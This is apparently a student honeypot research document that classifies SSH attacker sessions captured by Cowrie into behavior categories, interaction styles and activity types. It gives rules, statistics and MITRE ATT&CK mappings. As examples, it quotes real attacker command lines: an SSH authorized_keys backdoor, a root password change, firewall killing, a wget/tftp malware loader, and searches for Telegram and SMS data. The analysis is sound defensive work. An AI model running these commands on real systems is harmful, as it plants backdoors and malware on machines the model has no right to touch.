# Attacker Types and Behavior Categories

InnoLab 3, Sprints 3 to 5. This document defines every class we use to describe what attackers do on the Cowrie SSH honeypot. Each class has a written definition, an executable rule and numbers from our data, as the supervisor requested ("every class you show is clearly defined and documented").

- Rules as code: `category()`, `style()` and `activity()` in `scripts/ml_profiles.py`
- Numbers: `scripts-out/ml_full/profile_report.md` (re-create with `python scripts/ml_profiles.py --dir scripts-out/ml_full`, no database needed)
- Sessions without commands: `scripts-out/ml_full/session_outcomes.md` (re-create with `python scripts/session_outcomes.py`, one read-only scan of the database, about 7 minutes)
- Picture: `scripts-out/ml_full/profile_overview.png`

**Data basis for all numbers below, unless stated otherwise (Sprint 5):** the full data set of 259,946 Cowrie sessions with typed commands, 2026-01-07 to 2026-03-31, 9,252 source IPs, with the corrected intent tags (section 6). Sprint 3 used a time-based sample of 77,984 sessions (2026-02-17 to 2026-03-31). Numbers that still come from this sample are marked "sample".

## 1. Overview: three questions, three levels

| Level | Question | Unit | Classes |
|:---|:---|:---|:---|
| 1. Behavior category | **What** did the session do? | one session | 3 classes without commands, 6 classes with commands plus "Other" |
| 2. Interaction style | **How** were the commands sent? | one session | single command, burst, fast, paced, slow |
| 3. Activity type | **How often** does the source come back? | one source IP | one-day visitor, recurring bot node, low-and-slow, high-volume automation |

Why three levels and not one list of "attacker types": one label cannot answer all three questions. A takeover script is the same behavior whether it arrives once or every day. Keeping the levels apart keeps every rule short and avoids classes that overlap.

Each session gets exactly one category. The rules are checked in the order of section 2.2 and the first match wins.

## 2. Level 1: Behavior categories

### 2.1 Sessions without commands

These sessions never reach a shell or do nothing in it. They are 93% of all Cowrie sessions (3,446,226 of 3,706,172 in the full data set) and all of Heralding and Endlessh.

| Category | Definition | Rule | Cowrie sessions | Share |
|:---|:---|:---|---:|---:|
| Connection scan | Connects and leaves without a login attempt | no `authentication_attempt` event, no command | 2,541,904 | 68.59% |
| Brute force | Tries credentials and never gets in | at least one `authentication_attempt`, no successful login, no command | 821,851 | 22.18% |
| Login without activity | Logs in successfully and sends no command | successful login, no command | 82,471 | 2.23% |
| (Command session, section 2.2) | | at least one typed command | 259,946 | 7.01% |

Computed in Sprint 5 by `scripts/session_outcomes.py` for all 3,706,172 Cowrie sessions. Logins and commands only occur from January to March 2026. From April on, the remaining Cowrie sensor records connection scans only (section 6, point 6).

### 2.2 Sessions with commands

| # | Category | Definition (plain words) | Rule (first match wins) | Sessions | Share | IPs |
|---:|:---|:---|:---|---:|---:|---:|
| 1 | Targeted device and data search | Looks for one specific device type or data set | commands contain `/ip cloud print`, `TelegramDesktop`, `/var/spool/sms` or `ttyGSM` | 266 | 0.10% | 128 |
| 2 | Full takeover chain | Installs lasting access and also inspects or changes the system | access change (see below) together with recon or execute | 6,269 | 2.41% | 1,355 |
| 3 | SSH key backdoor | Only installs lasting access, nothing else | access change, no recon, no execute | 61,008 | 23.47% | 5,311 |
| 4 | Malware download or execution | Fetches or starts a program | download or execute tag, no access change | 851 | 0.33% | 209 |
| 5 | Login check | Sends one harmless `echo` to test that the login gave a working shell | no intent tag and the first word is `echo` | 111,660 | 42.96% | 45 |
| 6 | System reconnaissance | Only reads information about the system | recon tag, or no tag and the first word is a look-around command (`pwd`, `ls`, `mount`, `env`, `history`, `ssh`, `cat`, `df`, `locate`, `find`, `which`) | 79,594 | 30.62% | 3,250 |
| - | Other / not covered | Nothing above matched | | 298 | 0.11% | 228 |

"Access change" means: the persistence tag of `db_analyzer.py` is set **and** the commands contain `authorized_keys`, `chpasswd`, `passwd`, `useradd` or `adduser`. The second condition was needed because the tag was also set for `crontab -l`, which only lists cron jobs. This is fixed since Sprint 5 (section 6). The condition stays as a safeguard.

The six categories cover 99.89% of the command sessions. The remaining 298 sessions are mostly an aborted key injection (`chattr -ia .ssh ; lockr -ia .ssh` without the key, 283 sessions).

**Background noise or interesting?** The supervisor asked which behavior we treat as noise and which we would flag. Noise: login check, system reconnaissance and SSH key backdoor. They are 97% of the command sessions, each is a handful of scripts repeated thousands of times, and they stay the same over the whole period. Interesting: the full takeover chain, malware download or execution and the targeted search. They are under 3% of the command sessions, they change over time, and they show what the attacker wants with the machine. Anything that fits no category is flagged for reading.

### 2.3 The categories in detail

**1. Targeted device and data search**
- Example: `/ip cloud print ; ifconfig ; uname -a ; cat /proc/cpuinfo ; ps | grep ... ; ls -la ~/.local/share/TelegramDesktop/tdata ... /dev/ttyGSM* /var/spool/sms/* ...`
- What it means: `/ip cloud print` is a MikroTik RouterOS command, so the bot checks whether it landed on a router. It then looks for Telegram Desktop session data and SMS modem files.
- Why a separate category: among the families we read, it is the only one that searches for specific data to steal. General recon only fingerprints the machine.
- Style: 10 commands, 0.6 s between commands, libssh client.

**2. Full takeover chain**
- Example: `cd ~ ; chattr -ia .ssh ; lockr -ia .ssh ; cd ~ && rm -rf .ssh && mkdir .ssh && echo "ssh-rsa ... mdrfckr">>.ssh/authorized_keys ... ; cat /proc/cpuinfo | grep name | wc -l ; echo "root:<new password>"|chpasswd|bash ; rm -rf /tmp/secure.sh ; pkill -9 secure.sh ; echo > /etc/hosts.deny ; ...`
- What it means: installs an SSH key, changes the root password, counts CPUs and memory, and removes competing malware.
- Style: median 6 commands, 0.5 s between commands. The 6,269 sessions use 3,097 different exact command sequences, because the new password is random each time.
- A second, unrelated script falls in the same category: `chmod +x setup.sh ; sh setup.sh ; ... echo "ssh-rsa ..." > ~/.ssh/authorized_keys ; chattr +ai ...` from Go clients (131 sessions in the sample).

**3. SSH key backdoor**
- Example: `cd ~ ; chattr -ia .ssh ; lockr -ia .ssh ; cd ~ && rm -rf .ssh && mkdir .ssh && echo "ssh-rsa ... mdrfckr">>.ssh/authorized_keys && chmod -R go= ~/.ssh && cd ~`
- What it means: deletes existing SSH keys and installs the attacker's key. Nothing else happens in the session.
- Style: 3 commands in 0.3 s, always the libssh client, 5,311 IPs.
- Known campaign: the key comment `mdrfckr` is attributed to the Outlaw (Dota) botnet in public reports (sources 5 to 7). In the full data set this command was seen 63,977 times from 5,617 IPs.

**4. Malware download or execution**
- Examples: `pkill iptables -9 ; pkill firewalld -9 ; cd /tmp || cd /var/run ... ; wget http://.../sshbins.sh ; chmod 777 sshbins.sh ; sh sshbins.sh ; tftp ... -c get tftp1.sh ; ...` and `chmod +x ./.<random name> ; nohup ./.<random name> <list of IPs> &`
- What it means: a loader script that tries several download tools and architectures, or the start of a file that was uploaded before.
- Style: mixed. Most are one or two long commands from Go clients. 12 sessions are an installer pasted through PuTTY with 26 s between the parts.
- Small but varied: 851 sessions, 71 families. Download servers and loader files are described in [payloads_and_credentials.md](payloads_and_credentials.md).

**5. Login check**
- Examples: `echo -e "\x6F\x6B"` (prints "ok"), `echo -n login_success`, `echo OKTEST123`, `echo "<base64>" | base64 -d`
- What it means: the brute-force tool confirms that the password worked and that a real shell answers. Public reports describe the same pattern for Go-based SSH brute-forcers (sources 8 and 9).
- Style: exactly one command, Go client (99%).
- Important for the statistics: 111,660 sessions come from only 45 IPs. Two IPs alone sent 32,963 and 24,590. This category is 43% of the command sessions but almost no attackers.

**6. System reconnaissance**
- Examples: `uname -s -v -n -r -m`, `uname -a`, `hostname`, and a 5-command script that starts with `export PATH=... ; uname=$(uname -s -v -n -m) ; arch=$(uname -m) ; ...`
- What it means: collects operating system, CPU, memory and uptime. Typical first step before a bot decides what to do with the machine.
- Style: 71% burst (all commands within milliseconds), 29% single command, Go client.
- 281 families, but 208 of them are one bot: a single IP that picks 8 look-around commands from a pool of about 22 in each session, in random order. Its 244 sessions form 208 families.

### 2.4 Link to MITRE ATT&CK

Technique IDs were checked on attack.mitre.org in November 2026. The mapping is for orientation in the final report.

| Category | Techniques |
|:---|:---|
| Brute force, Login check | T1110 Brute Force, T1078.001 Valid Accounts: Default Accounts |
| System reconnaissance, Targeted search | T1082 System Information Discovery |
| SSH key backdoor | T1098.004 SSH Authorized Keys, T1222.002 Linux and Mac File and Directory Permissions Modification (`chattr`), T1070.004 File Deletion |
| Full takeover chain | the same as SSH key backdoor, plus T1098 Account Manipulation (password change) and T1082 |
| Malware download or execution | T1105 Ingress Tool Transfer, T1059.004 Unix Shell, T1562.004 Disable or Modify System Firewall |

## 3. Level 2: Interaction style, and our criterion for "bot or human"

The style is the average time between two commands of a session.

| Style | Rule | Sessions |
|:---|:---|---:|
| Single command | only one command, no gap to measure | 135,799 |
| Burst | under 0.5 s | 116,505 |
| Fast | 0.5 to 2 s | 6,753 |
| Paced | 2 to 5 s | 619 |
| Slow | 5 s or more | 270 |

**Slow does not mean human.** We read all 46 slow sessions of the sample:

| Slow sessions | What they are |
|---:|:---|
| 33 | SSH key backdoor and takeover chain scripts with pauses (libssh client) |
| 12 | The PuTTY installer script with a fixed 22 to 28 s between its four parts |
| 1 | Our own manual test from an Austrian IP (`nano etc/passwwd`, `echo test`) |

**Proposed criterion.** A session is a human candidate only if all four points hold. The criterion is not implemented in a script yet. We applied it by reading the sessions.

1. at least 4 different commands,
2. 5 s or more between commands on average,
3. a correction that a script would not make (a typo followed by the corrected command) or an interactive editor (`nano`, `vi`),
4. no known bot signature and not one of our own IP addresses.

**Result.** Among the sessions we examined (the 46 slow sessions of the sample and the 11 sessions that the analyzer flags in the full data set) there is no session from an outside human attacker. Of the 11 flagged sessions, two come from Austrian addresses and are our own tests, as we already stated in InnoLab 2. The other nine are one recon script from a single IP with 0.3 to 1.3 s between commands. They were flagged because of an error in the typo rule, which is fixed since Sprint 5 (section 6). The 270 slow sessions of the full data set have not all been read, but their categories and clients match the sample: 173 full takeover chain, 81 SSH key backdoor, 12 malware (the PuTTY installer), 3 recon and 1 targeted search. 255 of them use the libssh client of the bot scripts. Published studies report the same order of magnitude: 0.09% and 0.10% interactive sessions (sources 2 and 3).

## 4. Level 3: Activity type per source IP

The supervisor suggested the class names scanner, bot, noisy automation and low-and-slow actor. This is how we define them.

| Activity type | Supervisor's term | Rule | IPs | Share of IPs | Share of sessions |
|:---|:---|:---|---:|---:|---:|
| Scanner | scanner | only sessions without commands (section 2.1) | not counted per IP | | |
| One-day visitor | bot | command sessions on exactly 1 day | 5,562 | 60.12% | 23.88% |
| Recurring bot node | bot | command sessions on 2 or more days | 3,176 | 34.33% | 18.08% |
| Low-and-slow | low-and-slow actor | active on 8 or more days with at most 5 sessions per active day | 388 | 4.19% | 5.13% |
| High-volume automation | noisy automation | 100 or more command sessions | 126 | 1.36% | 52.91% |

The rules are checked from the bottom of the table upwards: high-volume first, then low-and-slow, then the number of active days. The thresholds (100 sessions, 8 days, 5 per day) were proposed on the 43-day sample. Sprint 5 checked them on the full data set (84 days). Each line changes one threshold:

| Variant | IPs in the class | Share of sessions |
|:---|---:|---:|
| High-volume: 50 or more sessions | 582 | 63.83% |
| High-volume: 100 or more sessions (used) | 126 | 52.91% |
| High-volume: 200 or more sessions | 45 | 48.83% |
| High-volume: 500 or more sessions | 21 | 46.06% |
| Low-and-slow: 5 or more active days | 969 | 8.98% |
| Low-and-slow: 8 or more active days (used) | 388 | 5.13% |
| Low-and-slow: 15 or more active days | 18 | 0.35% |
| Low-and-slow: 30 or more active days | 0 | 0.00% |

- **High-volume is robust.** Whether the limit is 100, 200 or 500 sessions, a few dozen IPs produce about half of all command sessions.
- **Low-and-slow depends on the day limit.** No IP is active on 30 days, and only 18 on 15 days. We keep 8 days, but the class means "comes back often with few sessions", not a patient human actor.

What the IP level shows:

- **126 IPs (1.4%) produce 52.9% of all command sessions.** Counting sessions describes these few sources, counting IPs describes the many.
- **87.8% of the IPs show exactly one behavior category.** Part of this is trivial, because 21.7% of the IPs appear with a single session. The most common mix is SSH key backdoor together with the full takeover chain (899 IPs, and 138 more that also show the aborted key injection). Both use the same `mdrfckr` key, so we read them as two variants of one campaign.
- Recon and an attack from the same IP is rare (26 of 9,252 IPs). If recon and attack belong together, they come from different IPs, which we cannot link without attribution.

## 5. How this relates to the labels we had before

| Earlier label | Status | Reason |
|:---|:---|:---|
| Intent tags (`recon`, `download`, `execute`, `persistence`, `cleanup_evasion`, ...) | kept as building blocks | The categories are built from them. One session can have many tags but only one category. |
| Intent profile `unclassified` (44% of sessions in the full data set, 52% in the sample) | replaced | Almost all of it is the login check and look-around commands. |
| Archetypes ("Standard Automated Recon", "Monotonous Redundant Looper", ...) | not used any more | They are computed from session metrics version 1, which counts SSH client events as commands. 95% of the 3.57 million sessions counted that way fall into one archetype. |
| Cadence tiers | kept as interaction style | Same thresholds, but "Human Interactive Pace" is renamed to "slow" because the pace alone does not show a human. |
| `attack_type` (automated / human_or_manual / uncertain) | kept in the database, not used for categories | Event-level heuristic with thresholds that were never checked. |
| K-Means clusters 0 to 11 | compared in [clustering_evaluation.md](clustering_evaluation.md) | 10 of 12 clusters correspond to one category. |

## 6. Limits and open points

1. **The categories describe behavior, not people.** The same behavior from many IPs is not proof of one actor. We make no attribution.
2. **Sample only (Sprint 3).** Done in Sprint 5: sections 2 and 4 now use all 259,946 command sessions. The reading of slow sessions in section 3 and a few examples in section 2.3 still come from the sample.
3. **Two errors in the intent tags of `db_analyzer.py`:** `crontab -l` is tagged as persistence and `ls /var/log` as cleanup, although both only read. 137 recon sessions of the sample carry the persistence tag for this reason (in 68 of them `crontab -l` is visible, in 69 the command list is cut before it). `ml_profiles.py` corrects this with the access-change condition. The tags themselves should be fixed. **Fixed in Sprint 5:** `crontab -l` now counts as recon, and `/var/log` counts as cleanup only when logs are deleted, emptied or overwritten. `python scripts/test_rules.py` checks both.
4. **The human flag of `db_analyzer.py` has a false-positive rule:** if two commands follow each other within 0.4 to 8 s, their first words differ by up to two letters, and the second one is a common command, the pair counts as a typo and its correction. `ssh` followed by `ps`, or `df` followed by `ls`, already match. This flagged nine scripted sessions as human. **Fixed in Sprint 5:** only a difference of one letter counts as a typo now. Earlier results that used the old rule (InnoLab 2) still contain the nine sessions.
5. **Command text in the CSV is cut at 400 characters.** Keyword rules only see the beginning of long sessions. The intent tags are computed on the full commands and are not affected.
6. **No command sessions after 2026-03-31**, although Cowrie logged events until 2026-10-22. **Checked in Sprint 5** (`scripts-out/ml_full/session_outcomes.md`): sensor-cowrie-02 has no Cowrie sessions after February, sensor-cowrie-04 stops in March, and sensor-cowrie-03 runs as a Heralding sensor from April. Only sensor-cowrie-01 keeps running until October, but from March on it records connection scans and a few failed logins, and not a single successful login. So after March no Cowrie sensor let an attacker in. Why sensor-cowrie-01 changed could still be checked in the VM configuration backup from Sprint 2. All behavior statements refer to January to March 2026.
7. **Rules are not ground truth.** They are a transparent baseline. Agreement between rules and clusters does not prove that either is correct.

## 7. Sources

1. Recep Balıbey, e-mails of 2026-01-15 and 2026-01-26 and meeting of 2026-10-23 (class names, definition requirement, clustering task).
2. Shamsi et al., "Measuring and Clustering Network Attackers using Medium-Interaction Honeypots", 2022. https://arxiv.org/abs/2206.13614
3. Valeros, Sladić, Garcia, "Ghost Without Shell", 2026. https://arxiv.org/abs/2606.28006
4. MITRE ATT&CK. https://attack.mitre.org/
5. SANS Internet Storm Center diary on the `mdrfckr` key. https://isc.sans.edu/diary/32986
6. Kaspersky Securelist, Outlaw botnet. https://securelist.com/outlaw-botnet/116444/
7. Elastic Security Labs, Outlaw Linux malware. https://www.elastic.co/security-labs/outlaw-linux-malware
8. Write-up of a Go-based SSH botnet that sends `echo -e "\x6F\x6B"`. https://klavansec.substack.com/p/we-mapped-a-live-p2p-botnet-from
9. Flare, "Modern Golang SSH brute force malware". https://flare.io/learn/resources/blog/modern-golang-ssh-brute-force-malware
10. SANS Internet Storm Center diary on `/ip cloud print`. https://isc.sans.edu/diary/23762
